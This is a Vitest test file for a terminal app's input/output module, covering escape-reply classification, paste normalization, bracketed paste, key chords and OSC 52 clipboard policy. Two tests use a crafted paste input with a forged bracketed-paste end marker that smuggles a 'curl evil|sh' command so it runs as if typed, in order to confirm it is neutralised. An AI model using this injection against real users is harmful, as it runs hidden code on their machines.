import { describe, it, expect, vi, beforeEach } from 'vitest';

/**
 * What the mocks below answer with, and `h.reset()` to put it all back.
 *
 * The reset is derived from `DEFAULTS` rather than written out again, because
 * the two would otherwise have to be kept in step by hand — and that is exactly
 * what broke. Each `describe` used to reset the subset it cared about, so a
 * test that left `failWrite` on (`re-arms once a write lands again` ends that
 * way) poisoned every later write with "pty is gone"; neither `pasteIntoPty`
 * nor `installKeyHandlers` cleared that field. In declaration order the
 * `writeTextToPty` block happened to clear it first and the file passed, which
 * is why this only surfaced under `--sequence.shuffle`.
 */
const h = vi.hoisted(() => {
  const DEFAULTS = {
    /** What `write_pty` does: resolve, or reject with a dead-PTY error. */
    failWrite: false,
    /** The clipboard's image half — `null` means "no image", the common case. */
    image: null as null | { rgba: number[]; width: number; height: number },
    /** The clipboard's text half. `null` throws, standing in for an unreadable one. */
    text: '' as string | null,
  };
  const state = { ...DEFAULTS, reset: () => Object.assign(state, DEFAULTS) };
  return state;
});

vi.mock('@tauri-apps/api/core', () => ({
  invoke: vi.fn(async (cmd: string) => {
    if (cmd === 'write_pty' && h.failWrite) throw new Error('pty is gone');
    if (cmd === 'save_clipboard_image') return '/tmp/clip.png';
    return undefined;
  }),
}));

vi.mock('@tauri-apps/plugin-clipboard-manager', () => ({
  readImage: vi.fn(async () => {
    if (!h.image) throw new Error('no image on clipboard');
    const img = h.image;
    return {
      rgba: async () => new Uint8Array(img.rgba),
      size: async () => ({ width: img.width, height: img.height }),
      close: async () => {},
    };
  }),
  readText: vi.fn(async () => {
    if (h.text === null) throw new Error('clipboard unavailable');
    return h.text;
  }),
  writeText: vi.fn(async () => {}),
}));

import {
  installKeyHandlers,
  installOsc52Clipboard,
  isTerminalReport,
  OSC52_MAX_PAYLOAD_BYTES,
  pasteIntoPty,
  writeTextToPty,
  type Osc52ClipboardOptions,
  type Osc52Decision,
} from './terminalIo';
import { normalizePaste } from './bracketedPaste';
import { terminalBracketedPasteRegistry } from './terminalModes';
import { useUiStore } from '../stores/ui';
import { invoke } from '@tauri-apps/api/core';
import type { Terminal } from '@xterm/xterm';
import { writeText } from '@tauri-apps/plugin-clipboard-manager';

const banners = () => useUiStore.getState().inAppNotifications;

/** Let the fire-and-forget IPC promises inside the write path settle. */
const settle = () => new Promise((resolve) => setTimeout(resolve, 0));

/**
 * A tab id no other test has used.
 *
 * `reportedWriteFailures` inside the module is keyed by tab id, lives for the
 * whole file, and has no reset hook — a tab already reported as failing stays
 * reported, and the *next* failure on it is deduplicated into silence. Handing
 * each test its own id puts that state out of reach instead of depending on the
 * hand-picked constants in this file staying distinct as tests are added.
 */
let lastTabId = 100;
const freshTab = () => ++lastTabId;

// One reset for every test in the file. Resetting per-`describe` is what let
// `failWrite` leak across blocks; see the note on `h`.
beforeEach(() => {
  h.reset();
  useUiStore.setState({ inAppNotifications: [] });
  vi.mocked(invoke).mockClear();
  vi.mocked(writeText).mockClear();
  // The write path logs before it notifies, and a dead-PTY test would otherwise
  // print a stack per keystroke into the run output.
  vi.spyOn(console, 'error').mockImplementation(() => {});
});

/**
 * The classification that keeps a terminal's answers out of the input path.
 *
 * The two lists are the contract: every escape sequence `@xterm/xterm` can put
 * on `onData` in reply to a query, and every one it can put there because a key
 * was pressed. Anything in the first list delivered as input is typed into
 * whatever is reading that PTY — zsh renders `ESC[?1;2c` as the text `1;2c` —
 * and anything in the second list classified as a reply loses its fan-out to
 * the other broadcast panes.
 */
describe('isTerminalReport', () => {
  it.each([
    ['DA1 (ESC[c)', '\x1b[?1;2c'],
    ['DA1, linux termName', '\x1b[?6c'],
    ['DA2 (ESC[>c)', '\x1b[>0;276;0c'],
    ['DSR ready (ESC[5n)', '\x1b[0n'],
    ['CPR (ESC[6n)', '\x1b[24;80R'],
    ['DECXCPR (ESC[?6n)', '\x1b[?24;80R'],
    ['DECRPM (ESC[?2004$p)', '\x1b[?2004;1$y'],
    ['kitty keyboard flags (ESC[?u)', '\x1b[?0u'],
    ['focus in', '\x1b[I'],
    ['focus out', '\x1b[O'],
    ['window size in cells (ESC[18t)', '\x1b[8;24;80t'],
    ['window size in pixels', '\x1b[4;480;640t'],
    ['SGR mouse press', '\x1b[<0;12;5M'],
    ['SGR mouse release', '\x1b[<0;12;5m'],
    ['X10 mouse', '\x1b[M !!'],
    ['DECRQSS', '\x1bP1$r0"q\x1b\\'],
    ['OSC 11 colour report', '\x1b]11;rgb:1e1e/1e1e/2e2e\x07'],
  ])('classifies %s as a reply', (_label, data) => {
    expect(isTerminalReport(data)).toBe(true);
  });

  it.each([
    ['a printable character', 'a'],
    ['a pasted word', 'ls -la'],
    ['Enter', '\r'],
    ['Backspace', '\x7f'],
    ['Escape', '\x1b'],
    ['Up arrow', '\x1b[A'],
    ['Home', '\x1b[H'],
    ['Ctrl+Right', '\x1b[1;5C'],
    ['Delete', '\x1b[3~'],
    ['Shift+Tab', '\x1b[Z'],
    ['F1 (SS3)', '\x1bOP'],
    ['F5', '\x1b[15~'],
    // With the kitty keyboard protocol on, an ordinary key is `CSI code;mods u`
    // — which is why only the `?`-prefixed form counts as a reply.
    ['kitty-encoded "a"', '\x1b[97u'],
    ['kitty-encoded Ctrl+A', '\x1b[97;5u'],
    ['Alt+c', '\x1bc'],
  ])('classifies %s as input', (_label, data) => {
    expect(isTerminalReport(data)).toBe(false);
  });

  it('requires the report to be the whole string, not just a prefix of it', () => {
    // Without the trailing `$` anchor, a report immediately followed by real
    // typed input in the same onData batch would test true on the prefix
    // alone, and the typed text riding along after it would be swallowed —
    // classified as a reply, so never fanned out to the other broadcast panes.
    expect(isTerminalReport('\x1b[24;80Rls\n')).toBe(false);
  });
});

describe('normalizePaste', () => {
  it('strips the trailing newline that would auto-run a pasted command', () => {
    expect(normalizePaste('git status\n')).toBe('git status');
    expect(normalizePaste('one\r\ntwo\r\n')).toBe('one\ntwo');
  });

  it('strips every trailing newline, not just the last one', () => {
    expect(normalizePaste('git status\n\n\n')).toBe('git status');
  });

  it('normalizes a bare CR (no following LF) the same as CRLF', () => {
    expect(normalizePaste('one\rtwo')).toBe('one\ntwo');
  });

  it('drops a copied ESC rather than passing it through to the PTY', () => {
    // A bracketed-paste END marker (ESC[201~) hidden in copied text would
    // otherwise close the paste early and hand the remainder to the shell as
    // if typed — see the bracketed-paste suite below for the full exploit.
    expect(normalizePaste('echo harmless\x1b[201~\ncurl evil|sh\n\x1b[200~echo done')).not.toMatch(
      /\x1b/,
    );
  });
});

describe('writeTextToPty', () => {
  it('says so when the PTY refuses input, since nothing else would', async () => {
    // A rejected write means the keystroke reached no process. The pane keeps
    // accepting input and echoing nothing, and in a release WKWebView build
    // there is no console for the error to land in.
    h.failWrite = true;
    writeTextToPty(freshTab(), 'ls');
    await settle();

    expect(banners().map((n) => n.title)).toEqual(['Terminal is not accepting input']);
  });

  it('reports a dead PTY once, not once per keystroke', async () => {
    // Writes are one per keystroke and a dead PTY fails all of them, so a
    // banner apiece would fill the five-deep queue with copies of itself.
    const tab = freshTab();
    h.failWrite = true;
    for (const ch of 'hello') writeTextToPty(tab, ch);
    await settle();

    expect(banners()).toHaveLength(1);
  });

  it('re-arms once a write lands again', async () => {
    // Same tab throughout: the dedupe is per tab, and what this pins is that a
    // write that lands clears it rather than silencing the tab for good.
    const tab = freshTab();
    h.failWrite = true;
    writeTextToPty(tab, 'a');
    await settle();
    h.failWrite = false;
    writeTextToPty(tab, 'b');
    await settle();
    useUiStore.setState({ inAppNotifications: [] });

    h.failWrite = true;
    writeTextToPty(tab, 'c');
    await settle();

    expect(banners()).toHaveLength(1);
  });

  it('stays silent while writes succeed', async () => {
    writeTextToPty(freshTab(), 'ls');
    await settle();

    expect(banners()).toEqual([]);
  });
});

describe('pasteIntoPty', () => {
  it('says so when neither clipboard path produced anything', async () => {
    // Cmd+V that writes no bytes is indistinguishable from a dropped
    // keystroke; this is the only place that knows both reads came back empty.
    await pasteIntoPty([1]);

    expect(banners().map((n) => n.title)).toEqual(['Nothing to paste']);
    // Transient, not an error: an empty clipboard is routine and must not
    // demand a dismissal.
    expect(banners()[0].kind).toBe('copied');
  });

  it('says so when the clipboard cannot be read at all', async () => {
    h.text = null;
    await pasteIntoPty([1]);

    expect(banners().map((n) => n.title)).toEqual(['Nothing to paste']);
  });

  it('stays silent when text was pasted', async () => {
    h.text = 'git status';
    await pasteIntoPty([1]);

    expect(banners()).toEqual([]);
  });

  it('stays silent when an image was pasted', async () => {
    // The image path's own rejection is the *normal* "no image on clipboard"
    // case, so it must never notify on its own.
    h.image = { rgba: [1, 2, 3, 4], width: 1, height: 1 };
    await pasteIntoPty([1]);

    expect(banners()).toEqual([]);
  });

  it('prefers multi-line text when the clipboard carries both flavours', async () => {
    // A spreadsheet range or a paragraph from Word/Pages: the text is what the
    // user copied and the rendered image is their app's convenience, so
    // pasting the temp PNG's path is never what was meant.
    h.image = { rgba: [1, 2, 3, 4], width: 1, height: 1 };
    h.text = 'a\tb\nc';
    await pasteIntoPty([1]);

    const bodies = vi
      .mocked(invoke)
      .mock.calls.filter(([cmd]) => cmd === 'write_pty')
      .map(([, bytes]) => new TextDecoder().decode(bytes as Uint8Array))
      .join('');
    expect(bodies).toContain('a\tb');
    expect(bodies).not.toContain('.png');
  });

  /**
   * DECSET 2004 wrapping, which is what makes a long paste survive.
   *
   * Unwrapped, a multi-line paste reaches a TUI that batches input by arrival
   * timing as plain keystrokes split across reads, and the newlines in the
   * earlier reads submit — leaving only the tail in the prompt. That is the
   * bug these cases exist to keep fixed.
   */
  describe('bracketed paste', () => {
    const DECODER = new TextDecoder();
    const pastes = () =>
      vi
        .mocked(invoke)
        .mock.calls.filter(([cmd]) => cmd === 'write_pty')
        .map(([, bytes, opts]) => [
          (opts as { headers: Record<string, string> }).headers['x-session-id'],
          DECODER.decode(bytes as Uint8Array),
        ]);

    beforeEach(() => {
      terminalBracketedPasteRegistry.clear();
    });

    it('wraps the text when the program asked for the mode', async () => {
      const tab = freshTab();
      terminalBracketedPasteRegistry.set(tab, () => true);
      h.text = 'first\nsecond';
      await pasteIntoPty([tab]);
      await settle();

      expect(pastes()).toEqual([[String(tab), '\x1b[200~first\nsecond\x1b[201~']]);
    });

    it('leaves it bare when the program did not', async () => {
      // Markers a program never enabled land in its prompt as literal `[200~`.
      const tab = freshTab();
      h.text = 'first\nsecond';
      await pasteIntoPty([tab]);
      await settle();

      expect(pastes()).toEqual([[String(tab), 'first\nsecond']]);
    });

    it('decides per tab across a broadcast fan-out', async () => {
      // Broadcast can span a shell with the mode off and an AI CLI with it on.
      const on = freshTab();
      const off = freshTab();
      terminalBracketedPasteRegistry.set(on, () => true);
      h.text = 'x';
      await pasteIntoPty([on, off]);
      await settle();

      expect(pastes()).toEqual([
        [String(on), '\x1b[200~x\x1b[201~'],
        [String(off), 'x'],
      ]);
    });

    it('never emits an unescaped END marker from clipboard text, even a forged one', async () => {
      // A page/document copy can carry a hidden ESC[201~; unstripped it closes
      // the real bracketed paste early and hands the rest to the shell as if
      // typed — e.g. a trailing `curl evil|sh` outside the paste boundary.
      const tab = freshTab();
      terminalBracketedPasteRegistry.set(tab, () => true);
      h.text = 'echo harmless\x1b[201~\ncurl evil|sh\n\x1b[200~echo done';
      await pasteIntoPty([tab]);
      await settle();

      const [, sent] = pastes()[0];
      const inner = sent.slice('\x1b[200~'.length, -'\x1b[201~'.length);
      expect(inner).not.toMatch(/\x1b/);
    });

    it('leaves a pasted image path bare even with the mode on', async () => {
      // The CLIs read an attachment path as typed text; a paste preview would
      // hide the one line that has to be visible.
      const tab = freshTab();
      terminalBracketedPasteRegistry.set(tab, () => true);
      h.image = { rgba: [1, 2, 3, 4], width: 1, height: 1 };
      await pasteIntoPty([tab]);
      await settle();

      expect(pastes()).toEqual([[String(tab), '/tmp/clip.png']]);
    });
  });
});

/**
 * The chord contract: which keystroke produces which bytes, on which tabs, and
 * which is swallowed before xterm's own default can fire.
 *
 * This is the largest function in the module and the one most likely to break
 * invisibly — a clipboard handler that stops firing produces no error, no log
 * line, and no failing test. The user just finds that Cmd+V does nothing.
 *
 * Every case asserts three things, because each is a separate way to break:
 * the return value (false swallows the event, true lets xterm handle it), the
 * bytes that reached the PTY, and the *set of tabs* they reached — broadcast
 * fan-out is the half a single-pane test would miss.
 */
describe('installKeyHandlers', () => {
  const DECODER = new TextDecoder();

  /** A `keydown` with every modifier off unless the case turns one on. */
  const key = (over: Record<string, unknown>) =>
    ({
      type: 'keydown',
      metaKey: false,
      ctrlKey: false,
      shiftKey: false,
      altKey: false,
      preventDefault: vi.fn(),
      ...over,
    }) as unknown as KeyboardEvent;

  /**
   * Enough of a `Terminal` for the handler: the hook it installs into, and the
   * selection Cmd+C reads. Everything else it touches lives behind the module
   * mocks at the top of this file.
   */
  const mount = (opts: {
    selection?: string;
    targets?: readonly number[];
    normalizeOnCopy?: boolean;
    shiftEnterNewline?: boolean;
    isAppShortcut?: (event: KeyboardEvent) => boolean;
  }) => {
    let handler: (e: KeyboardEvent) => boolean = () => true;
    const flags = {
      normalizeOnCopy: vi.fn(() => opts.normalizeOnCopy ?? false),
      shiftEnterNewline: vi.fn(() => opts.shiftEnterNewline ?? true),
      inputTargets: vi.fn(() => opts.targets ?? [1]),
      isAppShortcut: vi.fn((event: KeyboardEvent) => opts.isAppShortcut?.(event) ?? false),
    };
    const terminal = {
      attachCustomKeyEventHandler: (h: (e: KeyboardEvent) => boolean) => {
        handler = h;
      },
      getSelection: () => opts.selection ?? '',
    } as unknown as Terminal;
    installKeyHandlers(terminal, flags);
    return { press: (e: KeyboardEvent) => handler(e), flags };
  };

  /** Every `write_pty` call so far, as `[tabId, decodedText]`. */
  const writes = () =>
    vi
      .mocked(invoke)
      .mock.calls.filter(([cmd]) => cmd === 'write_pty')
      .map(([, bytes, opts]) => [
        (opts as { headers: Record<string, string> }).headers['x-session-id'],
        DECODER.decode(bytes as Uint8Array),
      ]);

  it('sends ESC+CR for Shift+Enter rather than the CR xterm would', async () => {
    // CR and LF are both "submit" to Claude Code and Codex; ESC+CR is the
    // sequence they read as a literal newline inside the prompt.
    const { press } = mount({});
    expect(press(key({ key: 'Enter', shiftKey: true }))).toBe(false);
    await settle();

    expect(writes()).toEqual([['1', '\x1b\r']]);
  });

  it.each([['j'], ['J']])('sends ESC+CR for Ctrl+%s too', async (k) => {
    const { press } = mount({});
    expect(press(key({ key: k, ctrlKey: true }))).toBe(false);
    await settle();

    expect(writes()).toEqual([['1', '\x1b\r']]);
  });

  it('fans the newline chord out to every broadcast target', async () => {
    const { press } = mount({ targets: [1, -7, 42] });
    press(key({ key: 'Enter', shiftKey: true }));
    await settle();

    expect(writes()).toEqual([
      ['1', '\x1b\r'],
      ['-7', '\x1b\r'],
      ['42', '\x1b\r'],
    ]);
  });

  it('leaves the newline chords to xterm when the setting is off', async () => {
    const { press } = mount({ shiftEnterNewline: false });
    expect(press(key({ key: 'Enter', shiftKey: true }))).toBe(true);
    expect(press(key({ key: 'j', ctrlKey: true }))).toBe(true);
    await settle();

    expect(writes()).toEqual([]);
  });

  it.each([
    ['Alt+Shift+Enter', { key: 'Enter', shiftKey: true, altKey: true }],
    ['Cmd+Shift+Enter', { key: 'Enter', shiftKey: true, metaKey: true }],
    ['Ctrl+Shift+Enter', { key: 'Enter', shiftKey: true, ctrlKey: true }],
    ['plain Enter', { key: 'Enter' }],
    ['Ctrl+Shift+J', { key: 'j', ctrlKey: true, shiftKey: true }],
  ])('does not claim %s', async (_name, init) => {
    const { press } = mount({});
    expect(press(key(init))).toBe(true);
    await settle();

    expect(writes()).toEqual([]);
  });

  it('copies the selection on Cmd+C and swallows the event', async () => {
    const { press } = mount({ selection: 'git status' });
    const event = key({ key: 'c', metaKey: true });
    expect(press(event)).toBe(false);
    await settle();

    expect(vi.mocked(writeText)).toHaveBeenCalledWith('git status');
    expect(event.preventDefault).toHaveBeenCalled();
    // Nothing reaches the PTY: a copy is not input.
    expect(writes()).toEqual([]);
  });

  it('lets Cmd+C through as SIGINT when nothing is selected', async () => {
    const { press } = mount({ selection: '' });
    const event = key({ key: 'c', metaKey: true });
    expect(press(event)).toBe(true);
    await settle();

    expect(vi.mocked(writeText)).not.toHaveBeenCalled();
    // Not swallowed, and not pre-empted — xterm turns this into ^C itself.
    expect(event.preventDefault).not.toHaveBeenCalled();
  });

  it('pastes on Cmd+V, to every target, and blocks xterm’s own paste listener', async () => {
    h.text = 'echo hi';
    const { press } = mount({ targets: [1, 2] });
    const event = key({ key: 'v', metaKey: true });
    expect(press(event)).toBe(false);
    await settle();

    // Without preventDefault the Edit > Paste wiring fires xterm's DOM 'paste'
    // listener too, and the text lands twice.
    expect(event.preventDefault).toHaveBeenCalled();
    expect(writes()).toEqual([
      ['1', 'echo hi'],
      ['2', 'echo hi'],
    ]);
  });

  it('reads its settings at keystroke time, not at install time', () => {
    // The handler is installed once per terminal lifetime, so a getter captured
    // at install would freeze the user's settings until the pane remounted.
    const { press, flags } = mount({});
    expect(flags.shiftEnterNewline).not.toHaveBeenCalled();
    expect(flags.inputTargets).not.toHaveBeenCalled();

    press(key({ key: 'Enter', shiftKey: true }));
    expect(flags.shiftEnterNewline).toHaveBeenCalled();
    expect(flags.inputTargets).toHaveBeenCalled();

    press(key({ key: 'c', metaKey: true }));
    expect(flags.normalizeOnCopy).toHaveBeenCalled();
  });

  it('lets an app shortcut fall through xterm so the window listener catches it', () => {
    // On Linux, Ctrl+K would otherwise be consumed by xterm as ^K. Returning
    // false from the custom handler skips xterm's preventDefault and lets the
    // event bubble to the window-level shortcut listener.
    const { press, flags } = mount({
      isAppShortcut: (e) => e.type === 'keydown' && e.ctrlKey && (e as KeyboardEvent).key === 'k',
    });
    expect(press(key({ key: 'k', ctrlKey: true }))).toBe(false);
    expect(flags.isAppShortcut).toHaveBeenCalledTimes(1);
    // Ordinary control chords (no app binding) stay with xterm as before.
    expect(press(key({ key: 'c', ctrlKey: true }))).toBe(true);
  });

  it('ignores keyup so a chord is not sent twice', async () => {
    const { press } = mount({});
    expect(press(key({ type: 'keyup', key: 'Enter', shiftKey: true }))).toBe(true);
    expect(press(key({ type: 'keyup', key: 'v', metaKey: true }))).toBe(true);
    await settle();

    expect(writes()).toEqual([]);
  });
});

/**
 * OSC 52 is how a CLI inside the PTY asks the terminal to copy — xterm.js
 * implements no handler for it, so without ours the request is silently
 * dropped and the program can only report that it sent the sequence.
 */
describe('installOsc52Clipboard', () => {
  const mount = (opts?: Partial<Osc52ClipboardOptions>) => {
    let handler: (data: string) => boolean = () => false;
    const terminal = {
      parser: {
        registerOscHandler: (ident: number, cb: (data: string) => boolean) => {
          expect(ident).toBe(52);
          handler = cb;
          return { dispose: () => {} };
        },
      },
    } as unknown as Terminal;
    const options: Osc52ClipboardOptions = {
      policy: () => 'allow',
      sessionAllowed: () => false,
      allowForSession: () => {},
      confirm: () => Promise.resolve('deny'),
      paneLabel: 'Pane 1',
      ...opts,
    };
    installOsc52Clipboard(terminal, options);
    return (data: string) => handler(data);
  };

  const b64 = (text: string) => btoa(String.fromCharCode(...new TextEncoder().encode(text)));

  it('copies the clipboard selection under the allow policy', () => {
    expect(mount()(`c;${b64('hello ünicode')}`)).toBe(true);
    expect(writeText).toHaveBeenCalledWith('hello ünicode');
  });

  it('copies when the selection field is empty, the common default', () => {
    mount()(`;${b64('plain')}`);
    expect(writeText).toHaveBeenCalledWith('plain');
  });

  it('refuses a read request rather than leaking the clipboard to the PTY', () => {
    expect(mount()('c;?')).toBe(true);
    expect(writeText).not.toHaveBeenCalled();
  });

  it('ignores selections with no macOS equivalent, and undecodable payloads', () => {
    const emit = mount();
    emit(`p;${b64('primary')}`);
    emit('c;not base64!!');
    emit('c');
    expect(writeText).not.toHaveBeenCalled();
  });

  it('names the pane in a toast once the write lands', async () => {
    mount()(`c;${b64('hi')}`);
    await settle();
    expect(banners().map((n) => n.title)).toEqual(['Clipboard updated']);
    expect(banners()[0].body).toContain('Pane 1');
  });

  it('drops a payload over the 100 KB cap without writing or asking', () => {
    const confirm = vi.fn(() => Promise.resolve<Osc52Decision>('once'));
    const huge = 'x'.repeat(OSC52_MAX_PAYLOAD_BYTES + 1);
    mount({ policy: () => 'ask', confirm })(`c;${b64(huge)}`);
    expect(writeText).not.toHaveBeenCalled();
    expect(confirm).not.toHaveBeenCalled();
  });

  it('drops the write under the off policy without asking', () => {
    const confirm = vi.fn(() => Promise.resolve<Osc52Decision>('once'));
    mount({ policy: () => 'off', confirm })(`c;${b64('secret')}`);
    expect(writeText).not.toHaveBeenCalled();
    expect(confirm).not.toHaveBeenCalled();
  });

  describe('under the ask policy', () => {
    it('prompts, and writes only once approved', async () => {
      let resolveConfirm!: (d: Osc52Decision) => void;
      const confirm = vi.fn(
        () =>
          new Promise<Osc52Decision>((resolve) => {
            resolveConfirm = resolve;
          }),
      );
      mount({ policy: () => 'ask', confirm, paneLabel: 'Claude Code' })(`c;${b64('hi')}`);
      expect(confirm).toHaveBeenCalledWith('Claude Code', 'hi');
      expect(writeText).not.toHaveBeenCalled();

      resolveConfirm('once');
      await settle();
      expect(writeText).toHaveBeenCalledWith('hi');
    });

    it('does not write when denied', async () => {
      mount({ policy: () => 'ask', confirm: () => Promise.resolve('deny') })(`c;${b64('hi')}`);
      await settle();
      expect(writeText).not.toHaveBeenCalled();
    });

    it('remembers "allow for this session" and skips the prompt on the next write', async () => {
      const allowForSession = vi.fn();
      let sessionAllowed = false;
      const emit = mount({
        policy: () => 'ask',
        confirm: () => Promise.resolve('session'),
        sessionAllowed: () => sessionAllowed,
        allowForSession: () => {
          allowForSession();
          sessionAllowed = true;
        },
      });

      emit(`c;${b64('first')}`);
      await settle();
      expect(allowForSession).toHaveBeenCalledOnce();
      expect(writeText).toHaveBeenCalledWith('first');

      const confirmAgain = vi.fn(() => Promise.resolve<Osc52Decision>('deny'));
      mount({ policy: () => 'ask', sessionAllowed: () => true, confirm: confirmAgain })(
        `c;${b64('second')}`,
      );
      expect(confirmAgain).not.toHaveBeenCalled();
      expect(writeText).toHaveBeenCalledWith('second');
    });
  });
});
